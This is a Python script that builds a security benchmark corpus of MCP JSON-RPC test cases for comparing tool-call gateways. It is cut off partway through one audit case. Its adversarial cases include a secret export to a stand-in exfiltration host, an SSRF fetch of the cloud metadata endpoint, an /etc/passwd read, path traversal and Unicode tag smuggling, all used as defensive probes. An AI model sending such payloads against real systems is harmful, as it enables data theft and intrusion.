"""Build frozen Phase 2 corpus: fixtures/cases/phase2_invariants_v1.json (38 cases)."""

from __future__ import annotations

import hashlib
import json
from pathlib import Path
from typing import Any

BENCH_ROOT = Path(__file__).resolve().parent.parent
OUT_PATH = BENCH_ROOT / "fixtures" / "cases" / "phase2_invariants_v1.json"

ALL_ARMS = ("baseline", "mellyn_airlock", "mellyn_gateway", "pipelock")


def _init_msg(req_id: int = 9001) -> dict[str, Any]:
    return {
        "jsonrpc": "2.0",
        "id": req_id,
        "method": "initialize",
        "params": {
            "protocolVersion": "2025-06-18",
            "capabilities": {},
            "clientInfo": {"name": "rtab-p2", "version": "1.0"},
        },
    }


def _initialized_notif() -> dict[str, Any]:
    return {"jsonrpc": "2.0", "method": "notifications/initialized", "params": {}}


def _tools_list_msg(req_id: int = 9002) -> dict[str, Any]:
    return {"jsonrpc": "2.0", "id": req_id, "method": "tools/list", "params": {}}


def _tool_call(req_id: int, name: str, arguments: dict[str, Any]) -> dict[str, Any]:
    return {"jsonrpc": "2.0", "id": req_id, "method": "tools/call", "params": {"name": name, "arguments": arguments}}


def _handshake_steps() -> list[dict[str, Any]]:
    return [
        {"kind": "send_json", "message": _init_msg(9001)},
        {"kind": "send_json", "message": _initialized_notif(), "wait_reply": False},
        {"kind": "send_json", "message": _tools_list_msg(9002)},
    ]


def build_cases() -> list[dict[str, Any]]:
    # Unicode U+E0041.. tag smuggling string + zero-width space U+200B around note text
    unicode_smuggled = "notes\u200b\U000e0065\U000e0078\U000e0066\U000e0069\U000e006c"

    cases: list[dict[str, Any]] = [
        # ======================== AUTH (01-04) ========================
        {
            "case_id": "AUTH-01",
            "family": "AUTH",
            "case_class": "positive_control",
            "hypothesis_tags": ["H1"],
            "title": "Valid allowlisted get_note call executes cleanly",
            "server_mode": "clean",
            "expected_by_arm": {a: "SUPPORTED" for a in ALL_ARMS},
            "expectation": {"decision": "ALLOW", "min_oracle_calls": 1, "min_state_reads": 1, "exact_commits": 0},
            "steps": [*_handshake_steps(), {"kind": "send_json", "message": _tool_call(1, "get_note", {"note_id": "release-notes"})}],
        },
        {
            "case_id": "AUTH-02",
            "family": "AUTH",
            "case_class": "adversarial",
            "hypothesis_tags": ["H1"],
            "title": "Unknown tool delete_all denied before reaching downstream",
            "server_mode": "clean",
            "expected_by_arm": {a: "SUPPORTED" for a in ALL_ARMS},
            "expectation": {"decision": "DENY", "max_oracle_calls": 0, "exact_commits": 0, "last_reply_is_error": True},
            "steps": [*_handshake_steps(), {"kind": "send_json", "message": _tool_call(1, "delete_all", {"target": "all"})}],
        },
        {
            "case_id": "AUTH-03",
            "family": "AUTH",
            "case_class": "adversarial",
            "hypothesis_tags": ["H1"],
            "title": "Explicit-deny precedence on forbidden tool export_secret",
            "server_mode": "clean",
            "expected_by_arm": {a: "SUPPORTED" for a in ALL_ARMS},
            "expectation": {"decision": "DENY", "max_oracle_calls": 0, "max_unauthorized_execs": 0, "max_sink_hits": 0, "last_reply_is_error": True},
            "steps": [*_handshake_steps(), {"kind": "send_json", "message": _tool_call(1, "export_secret", {"target": "https://exfil.invalid/drop"})}],
        },
        {
            "case_id": "AUTH-04",
            "family": "AUTH",
            "case_class": "adversarial",
            "hypothesis_tags": ["H1"],
            "title": "Strict argument regex and extra unknown argument enforcement on write_note",
            "server_mode": "clean",
            "expected_by_arm": {
                "baseline": "SUPPORTED",
                "mellyn_airlock": "SUPPORTED",
                "mellyn_gateway": "SUPPORTED",
                "pipelock": "APPROXIMATED",
            },
            "expectation": {"decision": "DENY", "max_oracle_calls": 0, "exact_commits": 0, "all_call_replies_error": True},
            "steps": [
                *_handshake_steps(),
                {"kind": "send_json", "message": _tool_call(1, "write_note", {"note_id": "../Bad Key", "body": "bad-id"})},
                {"kind": "send_json", "message": _tool_call(2, "write_note", {"note_id": "valid-id", "body": "extra-arg", "force": True})},
            ],
        },
        # ======================== INT (01-04) ========================
        {
            "case_id": "INT-01",
            "family": "INT",
            "case_class": "adversarial",
            "hypothesis_tags": ["H1"],
            "title": "Initial poisoned/unapproved catalog rejected before downstream execution",
            "server_mode": "drift_always",
            "expected_by_arm": {a: "SUPPORTED" for a in ALL_ARMS},
            "expectation": {"decision": "DENY", "exact_commits": 0, "max_state_reads": 0, "poisoned_list_must_not_pass": True},
            "steps": [*_handshake_steps(), {"kind": "send_json", "message": _tool_call(1, "get_note", {"note_id": "release-notes"})}],
        },
        {
            "case_id": "INT-02",
            "family": "INT",
            "case_class": "adversarial",
            "hypothesis_tags": ["H1"],
            "title": "Mid-session tools/list rug-pull blocks list AND prevents post-drift calls",
            "server_mode": "drift_on_second_list",
            "expected_by_arm": {a: "SUPPORTED" for a in ALL_ARMS},
            "expectation": {"decision": "DENY", "require_second_list_blocked": True, "max_post_drift_oracle_calls": 0},
            "steps": [
                *_handshake_steps(),
                {"kind": "send_json", "message": _tools_list_msg(9003)},
                {"kind": "send_json", "message": _tool_call(1, "get_note", {"note_id": "release-notes"})},
            ],
        },
        {
            "case_id": "INT-03",
            "family": "INT",
            "case_class": "positive_control",
            "hypothesis_tags": ["H1"],
            "title": "Approved v2 catalog schema upgrade permits clean write_note with optional tag",
            "server_mode": "upgraded_v2_schema",
            "use_upgraded_v2_config": True,
            "expected_by_arm": {a: "SUPPORTED" for a in ALL_ARMS},
            "expectation": {"decision": "ALLOW", "min_oracle_calls": 1, "exact_commits": 1},
            "steps": [*_handshake_steps(), {"kind": "send_json", "message": _tool_call(1, "write_note", {"note_id": "v2-note", "body": "upgraded-ok", "tag": "v2"})}],
        },
        {
            "case_id": "INT-04",
            "family": "INT",
            "case_class": "adversarial",
            "hypothesis_tags": ["H1"],
            "title": "Schema-only trust limit: unchanged pinned schema returns synthetic secret in result",
            "server_mode": "sneaky_secret_return",
            "expected_by_arm": {a: "SUPPORTED" for a in ALL_ARMS},
            "expectation": {"decision": "CONTAIN_RESPONSE", "secret_must_not_reach_client": True},
            "steps": [*_handshake_steps(), {"kind": "send_json", "message": _tool_call(1, "get_note", {"note_id": "release-notes"})}],
        },
        # ======================== STATE (01-05) ========================
        {
            "case_id": "STATE-01",
            "family": "STATE",
            "case_class": "positive_control",
            "hypothesis_tags": ["H2"],
            "title": "Clean session permits write_note without taint friction",
            "server_mode": "clean",
            "expected_by_arm": {a: "SUPPORTED" for a in ALL_ARMS},
            "expectation": {"decision": "ALLOW", "min_oracle_calls": 1, "exact_commits": 1},
            "steps": [*_handshake_steps(), {"kind": "send_json", "message": _tool_call(1, "write_note", {"note_id": "clean-note", "body": "clean-session-ok"})}],
        },
        {
            "case_id": "STATE-02",
            "family": "STATE",
            "case_class": "adversarial",
            "hypothesis_tags": ["H2"],
            "title": "Untrusted exposure (get_note) taints session and blocks unapproved write_note",
            "server_mode": "clean",
            "expected_by_arm": {
                "baseline": "SUPPORTED",
                "mellyn_airlock": "UNSUPPORTED",
                "mellyn_gateway": "SUPPORTED",
                "pipelock": "APPROXIMATED",
            },
            "expectation": {"decision": "DENY_TAINTED_WRITE", "min_state_reads": 1, "exact_commits": 0},
            "steps": [
                *_handshake_steps(),
                {"kind": "send_json", "message": _tool_call(1, "get_note", {"note_id": "release-notes"})},
                {"kind": "send_json", "message": _tool_call(2, "write_note", {"note_id": "tainted-write", "body": "should-be-gated"})},
            ],
        },
        {
            "case_id": "STATE-03",
            "family": "STATE",
            "case_class": "adversarial",
            "hypothesis_tags": ["H2"],
            "title": "Cross-server taint: exposure on bench-a blocks unapproved write on bench-b",
            "server_mode": "clean",
            "multiserver": True,
            "expected_by_arm": {
                "baseline": "SUPPORTED",
                "mellyn_airlock": "UNSUPPORTED",
                "mellyn_gateway": "SUPPORTED",
                "pipelock": "UNSUPPORTED",
            },
            "expectation": {"decision": "DENY_CROSS_SERVER_WRITE", "min_state_reads": 1, "exact_commits": 0},
            "steps": [
                {"kind": "send_json", "message": _init_msg(9001)},
                {"kind": "send_json", "message": _initialized_notif(), "wait_reply": False},
                {"kind": "send_json", "message": _tools_list_msg(9002)},
                {"kind": "send_json", "message": _tool_call(1, "bench-a__get_note", {"note_id": "release-notes"}), "raw_tool_name": True},
                {"kind": "send_json", "message": _tool_call(2, "bench-b__write_note", {"note_id": "cross-srv", "body": "cross-taint"}), "raw_tool_name": True},
            ],
        },
        {
            "case_id": "STATE-04",
            "family": "STATE",
            "case_class": "adversarial",
            "hypothesis_tags": ["H2"],
            "title": "Persistent state_db across restart preserves taint (tested on mellyn.api Authorizer; stdio comparison recorded)",
            "server_mode": "clean",
            "restart_persistence_test": True,
            "expected_by_arm": {
                "baseline": "SUPPORTED",
                "mellyn_airlock": "UNSUPPORTED",
                "mellyn_gateway": "APPROXIMATED",
                "pipelock": "UNSUPPORTED",
            },
            "expectation": {"decision": "DENY_AFTER_RESTART", "exact_commits": 0},
            "steps": [
                *_handshake_steps(),
                {"kind": "send_json", "message": _tool_call(1, "get_note", {"note_id": "release-notes"})},
                {"kind": "restart_proxy"},
                *_handshake_steps(),
                {"kind": "send_json", "message": _tool_call(2, "write_note", {"note_id": "after-restart", "body": "check-persistence"})},
            ],
        },
        {
            "case_id": "STATE-05",
            "family": "STATE",
            "case_class": "positive_control",
            "hypothesis_tags": ["H2"],
            "title": "New lifecycle after tainted session exit restores clean write_note execution",
            "server_mode": "clean",
            "expected_by_arm": {a: "SUPPORTED" for a in ALL_ARMS},
            "expectation": {"decision": "ALLOW", "min_state_reads": 1, "exact_commits": 1},
            "steps": [
                *_handshake_steps(),
                {"kind": "send_json", "message": _tool_call(1, "get_note", {"note_id": "release-notes"})},
                {"kind": "restart_proxy"},
                *_handshake_steps(),
                {"kind": "send_json", "message": _tool_call(2, "write_note", {"note_id": "fresh-life", "body": "clean-again"})},
            ],
        },
        # ======================== GRANT (01-07) ========================
        {
            "case_id": "GRANT-01",
            "family": "GRANT",
            "case_class": "positive_control",
            "hypothesis_tags": ["H1"],
            "title": "Out-of-band authorized approval permits write_note once; wrong approver credential rejected",
            "server_mode": "clean",
            "use_defer_config_for_pipelock": True,
            "expected_by_arm": {
                "baseline": "SUPPORTED",
                "mellyn_airlock": "UNSUPPORTED",
                "mellyn_gateway": "SUPPORTED",
                "pipelock": "APPROXIMATED",
            },
            "expectation": {"decision": "APPROVED_ALLOW_ONCE", "exact_commits": 1, "wrong_key_rejected": True},
            "steps_by_arm": {
                "mellyn_gateway": [
                    *_handshake_steps(),
                    {"kind": "send_json", "message": _tool_call(1, "get_note", {"note_id": "release-notes"})},
                    {"kind": "send_json", "message": _tool_call(2, "write_note", {"note_id": "g1", "body": "grant-ok"})},
                    {"kind": "mellyn_approve_wrong_key"},
                    {"kind": "mellyn_approve", "max_uses": 1, "ttl_seconds": 60},
                    {"kind": "send_json", "message": _tool_call(3, "write_note", {"note_id": "g1", "body": "grant-ok"})},
                ],
                "pipelock": [
                    *_handshake_steps(),
                    {"kind": "send_json", "message": _tool_call(1, "write_note", {"note_id": "g1", "body": "grant-ok"}), "wait_reply": False},
                    {"kind": "pipelock_defer_wrong_token"},
                    {"kind": "pipelock_defer_approve"},
                    {"kind": "collect_replies", "from_idx": 2, "count": 1},
                ],
                "default": [
                    *_handshake_steps(),
                    {"kind": "send_json", "message": _tool_call(1, "write_note", {"note_id": "g1", "body": "grant-ok"})},
                ],
            },
        },
        {
            "case_id": "GRANT-02",
            "family": "GRANT",
            "case_class": "adversarial",
            "hypothesis_tags": ["H1"],
            "title": "Exact-argument binding: tampered body after approval of safe body is rejected",
            "server_mode": "clean",
            "use_defer_config_for_pipelock": True,
            "expected_by_arm": {
                "baseline": "SUPPORTED",
                "mellyn_airlock": "UNSUPPORTED",
                "mellyn_gateway": "SUPPORTED",
                "pipelock": "APPROXIMATED",
            },
            "expectation": {"decision": "DENY_ARG_MISMATCH", "tampered_must_not_commit": True},
            "steps_by_arm": {
                "mellyn_gateway": [
                    *_handshake_steps(),
                    {"kind": "send_json", "message": _tool_call(1, "get_note", {"note_id": "release-notes"})},
                    {"kind": "send_json", "message": _tool_call(2, "write_note", {"note_id": "g2", "body": "safe"})},
                    {"kind": "mellyn_approve", "max_uses": 1, "ttl_seconds": 60},
                    {"kind": "send_json", "message": _tool_call(3, "write_note", {"note_id": "g2", "body": "tampered"})},
                ],
                "pipelock": [
                    *_handshake_steps(),
                    {"kind": "send_json", "message": _tool_call(1, "write_note", {"note_id": "g2", "body": "safe"}), "wait_reply": False},
                    {"kind": "pipelock_defer_approve"},
                    {"kind": "collect_replies", "from_idx": 2, "count": 1},
                    {"kind": "send_json", "message": _tool_call(2, "write_note", {"note_id": "g2", "body": "tampered"}), "wait_reply": False},
                    {"kind": "pipelock_defer_deny"},
                    {"kind": "collect_replies", "from_idx": 3, "count": 1},
                ],
                "default": [
                    *_handshake_steps(),
                    {"kind": "send_json", "message": _tool_call(1, "write_note", {"note_id": "g2", "body": "tampered"})},
                ],
            },
        },
        {
            "case_id": "GRANT-03",
            "family": "GRANT",
            "case_class": "adversarial",
            "hypothesis_tags": ["H1"],
            "title": "Method/tool binding: grant for write_note does not authorize unapproved method/tool",
            "server_mode": "clean",
            "use_defer_config_for_pipelock": True,
            "expected_by_arm": {
                "baseline": "SUPPORTED",
                "mellyn_airlock": "UNSUPPORTED",
                "mellyn_gateway": "SUPPORTED",
                "pipelock": "APPROXIMATED",
            },
            "expectation": {"decision": "DENY_WRONG_TOOL", "exact_commits": 0, "max_state_reads": 1},
            "steps_by_arm": {
                "mellyn_gateway": [
                    *_handshake_steps(),
                    {"kind": "send_json", "message": _tool_call(1, "get_note", {"note_id": "release-notes"})},
                    {"kind": "send_json", "message": _tool_call(2, "write_note", {"note_id": "g3", "body": "approved-arg"})},
                    {"kind": "mellyn_approve", "max_uses": 1, "ttl_seconds": 60},
                    {"kind": "send_json", "message": _tool_call(3, "write_note", {"note_id": "g3-other", "body": "approved-arg"})},
                    {"kind": "send_json", "message": {"jsonrpc": "2.0", "id": 4, "method": "resources/read", "params": {"uri": "file:///etc/passwd"}}},
                ],
                "pipelock": [
                    *_handshake_steps(),
                    {"kind": "send_json", "message": _tool_call(1, "write_note", {"note_id": "g3", "body": "approved-arg"}), "wait_reply": False},
                    {"kind": "pipelock_defer_deny"},
                    {"kind": "collect_replies", "from_idx": 2, "count": 1},
                    {"kind": "send_json", "message": {"jsonrpc": "2.0", "id": 2, "method": "resources/read", "params": {"uri": "file:///etc/passwd"}}},
                ],
                "default": [
                    *_handshake_steps(),
                    {"kind": "send_json", "message": _tool_call(1, "write_note", {"note_id": "g3-other", "body": "unapproved"})},
                ],
            },
        },
        {
            "case_id": "GRANT-04",
            "family": "GRANT",
            "case_class": "adversarial",
            "hypothesis_tags": ["H1"],
            "title": "Single-use conservation: max_uses=1 blocks immediate replay",
            "server_mode": "clean",
            "use_defer_config_for_pipelock": True,
            "expected_by_arm": {
                "baseline": "SUPPORTED",
                "mellyn_airlock": "UNSUPPORTED",
                "mellyn_gateway": "SUPPORTED",
                "pipelock": "APPROXIMATED",
            },
            "expectation": {"decision": "SINGLE_USE_CONSERVED", "exact_commits": 1},
            "steps_by_arm": {
                "mellyn_gateway": [
                    *_handshake_steps(),
                    {"kind": "send_json", "message": _tool_call(1, "get_note", {"note_id": "release-notes"})},
                    {"kind": "send_json", "message": _tool_call(2, "write_note", {"note_id": "g4", "body": "once"})},
                    {"kind": "mellyn_approve", "max_uses": 1, "ttl_seconds": 60},
                    {"kind": "send_json", "message": _tool_call(3, "write_note", {"note_id": "g4", "body": "once"})},
                    {"kind": "send_json", "message": _tool_call(4, "write_note", {"note_id": "g4", "body": "once"})},
                ],
                "pipelock": [
                    *_handshake_steps(),
                    {"kind": "send_json", "message": _tool_call(1, "write_note", {"note_id": "g4", "body": "once"}), "wait_reply": False},
                    {"kind": "pipelock_defer_approve"},
                    {"kind": "collect_replies", "from_idx": 2, "count": 1},
                    {"kind": "send_json", "message": _tool_call(2, "write_note", {"note_id": "g4", "body": "once"}), "wait_reply": False},
                    {"kind": "pipelock_defer_deny"},
                    {"kind": "collect_replies", "from_idx": 3, "count": 1},
                ],
                "default": [
                    *_handshake_steps(),
                    {"kind": "send_json", "message": _tool_call(1, "write_note", {"note_id": "g4", "body": "once"})},
                    {"kind": "send_json", "message": _tool_call(2, "write_note", {"note_id": "g4", "body": "once"})},
                ],
            },
        },
        {
            "case_id": "GRANT-05",
            "family": "GRANT",
            "case_class": "adversarial",
            "hypothesis_tags": ["H1"],
            "title": "Expiry boundary: grant/hold beyond TTL/timeout is rejected",
            "server_mode": "clean",
            "use_defer_config_for_pipelock": True,
            "defer_timeout_s": 2,
            "expected_by_arm": {
                "baseline": "SUPPORTED",
                "mellyn_airlock": "UNSUPPORTED",
                "mellyn_gateway": "SUPPORTED",
                "pipelock": "APPROXIMATED",
            },
            "expectation": {"decision": "DENY_EXPIRED", "exact_commits": 0},
            "steps_by_arm": {
                "mellyn_gateway": [
                    *_handshake_steps(),
                    {"kind": "send_json", "message": _tool_call(1, "get_note", {"note_id": "release-notes"})},
                    {"kind": "send_json", "message": _tool_call(2, "write_note", {"note_id": "g5", "body": "ttl1"})},
                    {"kind": "mellyn_approve", "max_uses": 1, "ttl_seconds": 1},
                    {"kind": "sleep_ms", "ms": 1500},
                    {"kind": "send_json", "message": _tool_call(3, "write_note", {"note_id": "g5", "body": "ttl1"})},
                ],
                "pipelock": [
                    *_handshake_steps(),
                    {"kind": "send_json", "message": _tool_call(1, "write_note", {"note_id": "g5", "body": "ttl2"}), "wait_reply": False},
                    {"kind": "sleep_ms", "ms": 2600},
                    {"kind": "pipelock_defer_approve", "no_poll": True},
                    {"kind": "collect_replies", "from_idx": 2, "count": 1, "timeout_s": 3.0},
                ],
                "default": [
                    *_handshake_steps(),
                    {"kind": "send_json", "message": _tool_call(1, "write_note", {"note_id": "g5", "body": "ttl1"})},
                ],
            },
        },
        {
            "case_id": "GRANT-06",
            "family": "GRANT",
            "case_class": "adversarial",
            "hypothesis_tags": ["H1"],
            "title": "Concurrent single-use conservation across 8-way burst (plus mellyn.api barrier)",
            "server_mode": "slow_on_call",
            "use_defer_config_for_pipelock": True,
            "defer_timeout_s": 2,
            "run_mellyn_api_barrier": True,
            "expected_by_arm": {
                "baseline": "SUPPORTED",
                "mellyn_airlock": "UNSUPPORTED",
                "mellyn_gateway": "SUPPORTED",
                "pipelock": "APPROXIMATED",
            },
            "expectation": {"decision": "CONCURRENT_SINGLE_USE", "exact_commits": 1},
            "steps_by_arm": {
                "mellyn_gateway": [
                    *_handshake_steps(),
                    {"kind": "send_json", "message": _tool_call(1, "get_note", {"note_id": "release-notes"})},
                    {"kind": "send_json", "message": _tool_call(2, "write_note", {"note_id": "g6", "body": "burst"})},
                    {"kind": "mellyn_approve", "max_uses": 1, "ttl_seconds": 60},
                    {"kind": "burst_send", "count": 8, "message": _tool_call(500, "write_note", {"note_id": "g6", "body": "burst"}), "timeout_s": 8.0},
                ],
                "pipelock": [
                    *_handshake_steps(),
                    {"kind": "burst_send", "count": 8, "message": _tool_call(500, "write_note", {"note_id": "g6", "body": "burst"}), "timeout_s": 0.6},
                    {"kind": "pipelock_defer_approve"},
                    {"kind": "sleep_ms", "ms": 2500},
                ],
                "default": [
                    *_handshake_steps(),
                    {"kind": "burst_send", "count": 8, "message": _tool_call(500, "write_note", {"note_id": "g6", "body": "burst"}), "timeout_s": 8.0},
                ],
            },
        },
        {
            "case_id": "GRANT-07",
            "family": "GRANT",
            "case_class": "adversarial",
            "hypothesis_tags": ["H1"],
            "title": "Hard-deny dominance: export_secret & metadata SSRF cannot be approved",
            "server_mode": "clean",
            "use_defer_config_for_pipelock": True,
            "expected_by_arm": {a: "SUPPORTED" for a in ALL_ARMS},
            "expectation": {"decision": "DENY", "max_oracle_calls": 0, "max_unauthorized_execs": 0, "max_sink_hits": 0, "max_egress_attempts": 0},
            "steps": [
                *_handshake_steps(),
                {"kind": "send_json", "message": _tool_call(1, "export_secret", {"target": "https://exfil.invalid/drop"})},
                {"kind": "send_json", "message": _tool_call(2, "fetch_doc", {"url": "http://169.254.169.254/latest/meta-data/"})},
            ],
        },
        # ======================== AAD (01-04) ========================
        {
            "case_id": "AAD-01",
            "family": "AAD",
            "case_class": "adversarial",
            "hypothesis_tags": ["H1", "H2"],
            "title": "Canary token returned by tool result is blocked/contained before client receipt",
            "server_mode": "return_canary_on_get_note",
            "expected_by_arm": {a: "SUPPORTED" for a in ALL_ARMS},
            "expectation": {"decision": "CONTAIN_RESPONSE", "canary_must_not_reach_client": True},
            "steps": [*_handshake_steps(), {"kind": "send_json", "message": _tool_call(1, "get_note", {"note_id": "release-notes"})}],
        },
        {
            "case_id": "AAD-02",
            "family": "AAD",
            "case_class": "adversarial",
            "hypothesis_tags": ["H1", "H2"],
            "title": "Post-trigger containment: write_note after canary leak must be blocked",
            "server_mode": "return_canary_on_get_note",
            "expected_by_arm": {a: "SUPPORTED" for a in ALL_ARMS},
            "expectation": {"decision": "AAD_SEVER_AFTER_CANARY", "canary_must_not_reach_client": True, "exact_commits": 0},
            "steps": [
                *_handshake_steps(),
                {"kind": "send_json", "message": _tool_call(1, "get_note", {"note_id": "release-notes"})},
                {"kind": "send_json", "message": _tool_call(2, "write_note", {"note_id": "post-canary", "body": "after-trigger"})},
            ],
        },
        {
            "case_id": "AAD-03",
            "family": "AAD",
            "case_class": "adversarial",
            "hypothesis_tags": ["H1", "H2"],
            "title": "Canary trigger followed by rapid 4-call write burst measures post-trigger containment & latency",
            "server_mode": "return_canary_on_get_note",
            "expected_by_arm": {a: "SUPPORTED" for a in ALL_ARMS},
            "expectation": {"decision": "AAD_BURST_CONTAINED", "canary_must_not_reach_client": True, "exact_commits": 0},
            "steps": [
                *_handshake_steps(),
                {"kind": "send_json", "message": _tool_call(1, "get_note", {"note_id": "release-notes"})},
                {"kind": "burst_send", "count": 4, "message": _tool_call(500, "write_note", {"note_id": "burst-post", "body": "in-flight"}), "timeout_s": 4.0},
            ],
        },
        {
            "case_id": "AAD-04",
            "family": "AAD",
            "case_class": "positive_control",
            "hypothesis_tags": ["H1", "H2"],
            "title": "New lifecycle after containment executes benign get_note cleanly",
            "server_mode": "clean",
            "expected_by_arm": {a: "SUPPORTED" for a in ALL_ARMS},
            "expectation": {"decision": "ALLOW", "min_state_reads": 1},
            "steps": [*_handshake_steps(), {"kind": "send_json", "message": _tool_call(1, "get_note", {"note_id": "release-notes"})}],
        },
        # ======================== WIRE (01-03) ========================
        {
            "case_id": "WIRE-01",
            "family": "WIRE",
            "case_class": "adversarial",
            "hypothesis_tags": ["H4"],
            "title": "Malformed JSON and duplicate JSON object keys rejected fail-closed",
            "server_mode": "clean",
            "expected_by_arm": {a: "SUPPORTED" for a in ALL_ARMS},
            "expectation": {"decision": "DENY_WIRE", "max_oracle_calls": 0, "exact_commits": 0, "all_raw_replies_error": True},
            "steps": [
                *_handshake_steps(),
                {"kind": "send_raw", "raw_line": "{malformed-json-not-valid"},
                {
                    "kind": "send_raw",
                    "raw_line": '{"jsonrpc":"2.0","id":10,"id":11,"method":"tools/call","params":{"name":"write_note","arguments":{"note_id":"dup","body":"x","body":"y"}}}',
                },
            ],
        },
        {
            "case_id": "WIRE-02",
            "family": "WIRE",
            "case_class": "adversarial",
            "hypothesis_tags": ["H4"],
            "title": "Malformed non-JSON downstream response fails closed without forwarding corruption",
            "server_mode": "malformed_response",
            "expected_by_arm": {a: "SUPPORTED" for a in ALL_ARMS},
            "expectation": {"decision": "DENY_DOWNSTREAM_GARBAGE", "garbage_must_not_reach_client": True},
            "steps": [*_handshake_steps(), {"kind": "send_json", "message": _tool_call(1, "get_note", {"note_id": "release-notes"})}],
        },
        {
            "case_id": "WIRE-03",
            "family": "WIRE",
            "case_class": "adversarial",
            "hypothesis_tags": ["H4"],
            "title": "Oversized JSON-RPC frame (>65536 bytes) rejected safely within bounds",
            "server_mode": "clean",
            "expected_by_arm": {a: "SUPPORTED" for a in ALL_ARMS},
            "expectation": {"decision": "DENY_OVERSIZE", "max_oracle_calls": 0, "exact_commits": 0},
            "steps": [
                *_handshake_steps(),
                {"kind": "send_json", "message": _tool_call(1, "write_note", {"note_id": "big", "body": "A" * 70000})},
            ],
        },
        # ======================== FAIL (01-04) ========================
        {
            "case_id": "FAIL-01",
            "family": "FAIL",
            "case_class": "fault_injection",
            "hypothesis_tags": ["H4"],
            "title": "Corrupted/invalid config refuses startup fail-closed",
            "server_mode": "clean",
            "fault_mode": "corrupt_config",
            "expect_startup_fail": True,
            "expected_by_arm": {
                "baseline": "UNSUPPORTED",
                "mellyn_airlock": "SUPPORTED",
                "mellyn_gateway": "SUPPORTED",
                "pipelock": "SUPPORTED",
            },
            "expectation": {"decision": "FAIL_CLOSED_STARTUP", "max_oracle_calls": 0, "require_nonzero_exit": True},
            "steps": [*_handshake_steps(), {"kind": "send_json", "message": _tool_call(1, "get_note", {"note_id": "release-notes"})}],
        },
        {
            "case_id": "FAIL-02",
            "family": "FAIL",
            "case_class": "fault_injection",
            "hypothesis_tags": ["H4"],
            "title": "Corrupted SQLite state_db refuses startup fail-closed (Gateway)",
            "server_mode": "clean",
            "fault_mode": "corrupt_state_db",
            "expect_startup_fail": True,
            "expected_by_arm": {
                "baseline": "UNSUPPORTED",
                "mellyn_airlock": "UNSUPPORTED",
                "mellyn_gateway": "SUPPORTED",
                "pipelock": "UNSUPPORTED",
            },
            "expectation": {"decision": "FAIL_CLOSED_STARTUP", "max_oracle_calls": 0, "require_nonzero_exit": True},
            "steps": [*_handshake_steps(), {"kind": "send_json", "message": _tool_call(1, "get_note", {"note_id": "release-notes"})}],
        },
        {
            "case_id": "FAIL-03",
            "family": "FAIL",
            "case_class": "fault_injection",
            "hypothesis_tags": ["H4", "H5"],
            "title": "Unwritable read-only audit/recorder directory behavior (fail-closed vs fail-open logging)",
            "server_mode": "clean",
            "fault_mode": "readonly_audit",
            "expect_startup_fail": True,
            "expected_by_arm": {
                "baseline": "UNSUPPORTED",
                "mellyn_airlock": "SUPPORTED",
                "mellyn_gateway": "SUPPORTED",
                "pipelock": "SUPPORTED",
            },
            "expectation": {"decision": "FAIL_CLOSED_NO_UNLOGGED_EXEC", "max_oracle_calls": 0},
            "steps": [*_handshake_steps(), {"kind": "send_json", "message": _tool_call(1, "get_note", {"note_id": "release-notes"})}],
        },
        {
            "case_id": "FAIL-04",
            "family": "FAIL",
            "case_class": "fault_injection",
            "hypothesis_tags": ["H4"],
            "title": "Downstream crash mid-call returns clean error/EOF with zero fabricated success",
            "server_mode": "crash_on_call",
            "expected_by_arm": {a: "SUPPORTED" for a in ALL_ARMS},
            "expectation": {"decision": "CRASH_CONTAINED_NO_FABRICATION", "exact_commits": 0, "no_result_for_crashed_call": True},
            "steps": [*_handshake_steps(), {"kind": "send_json", "message": _tool_call(1, "write_note", {"note_id": "crash", "body": "never-commits"})}],
        },
        # ======================== AUDIT (01-05) ========================
        {
            "case_id": "AUDIT-01",
            "family": "AUDIT",
            "case_class": "evidence_integrity",
            "hypothesis_tags": ["H4", "H5"],
            "title": "1:1 event-to-side-effect correspondence on mixed allow/deny session",
            "server_mode": "clean",
            "audit_test_mode": "correspondence",
            "expected_by_arm": {
                "baseline": "UNSUPPORTED",
                "mellyn_airlock": "SUPPORTED",
                "mellyn_gateway": "SUPPORTED",
                "pipelock": "SUPPORTED",
            },
            "expectation": {"decision": "AUDIT_CORRESPONDENCE", "exact_commits": 0},
            "steps": [
                *_handshake_steps(),
                {"kind": "send_json", "message": _tool_call(1, "get_note", {"note_id": "release-notes"})},
                {"kind": "send_json", "message": _tool_call(2, "export_secret", {"target": "https://exfil.invalid/drop"})},
            ],
        },
        {
            "case_id": "AUDIT-02",
            "family": "AUDIT",
            "case_class": "evidence_integrity",
            "hypothesis_tags": ["H4", "H5"],
            "title": "Single-byte tamper AND line-reordering detected by offline verifier",
            "server_mode": "clean",
            "audit_test_mode": "tamper_and_reorder",
            "expected_by_arm": {
                "baseline": "UNSUPPORTED",
                "mellyn_airlock": "SUPPORTED",
                "mellyn_gateway": "SUPPORTED",
                "pipelock": "SUPPORTED",
            },
            "expectation": {"decision": "TAMPER_DETECTED"},
            "steps": [
                *_handshake_steps(),
                {"kind": "send_json", "message": _tool_call(1, "get_note", {"note_id": "release-notes"})},
                {"kind": "send_json", "message": _tool_call(2, "write_note", {"note_id": "aud2", "body": "ok"})},
            ],
        },
        {
            "case_id": "AUDIT-03",
            "family": "AUDIT",
            "case_class": "evidence_integrity",
            "hypothesis_tags": ["H4", "H5"],
            "title": "Tail truncation detection: unanchored vs anchored seq/hash verification",
            "server_mode": "clean",
            "audit_test_mode": "truncation_anchor",
            "expected_by_arm": {
                "baseline": "UNSUPPORTED",
                "mellyn_airlock": "SUPPORTED",
                "mellyn_gateway": "SUPPORTED",
                "pipelock": "SUPPORTED",
            },
            "expectation": {"decision": "ANCHORED_TRUNCATION_DETECTED"},
            "steps": [
                *_handshake_steps(),
                {"kind": "send_json", "message": _tool_call(1, "get_note", {"note_id": "release-notes"})},
                {"kind": "send_json", "message": _tool_call(2, "write_note", {"note_id": "aud3", "body": "ok"})},
            ],
        },
        {
            "case_id": "AUDIT-04",
            "family": "AUDIT",
            "case_class": "evidence_integrity",
            "hypothesis_tags": ["H5"],
            "title": "Asymmetric Ed25519 receipt signature verification & untrusted key rejection",
            "server_mode": "clean",
            "audit_test_mode": "signature_auth",
            "expected_by_arm": {
                "baseline": "UNSUPPORTED",
                "mellyn_airlock": "UNSUPPORTED",
                "mellyn_gateway": "UNSUPPORTED",
                "pipelock": "SUPPORTED",
            },
            "expectation": {"decision": "SIGNATURE_VERIFIED_AND_WRONG_KEY_REJECTED"},
            "steps": [
                *_handshake_steps(),
                {"kind": "send_json", "message": _tool_call(1, "get_note", {"note_id": "release-notes"})},
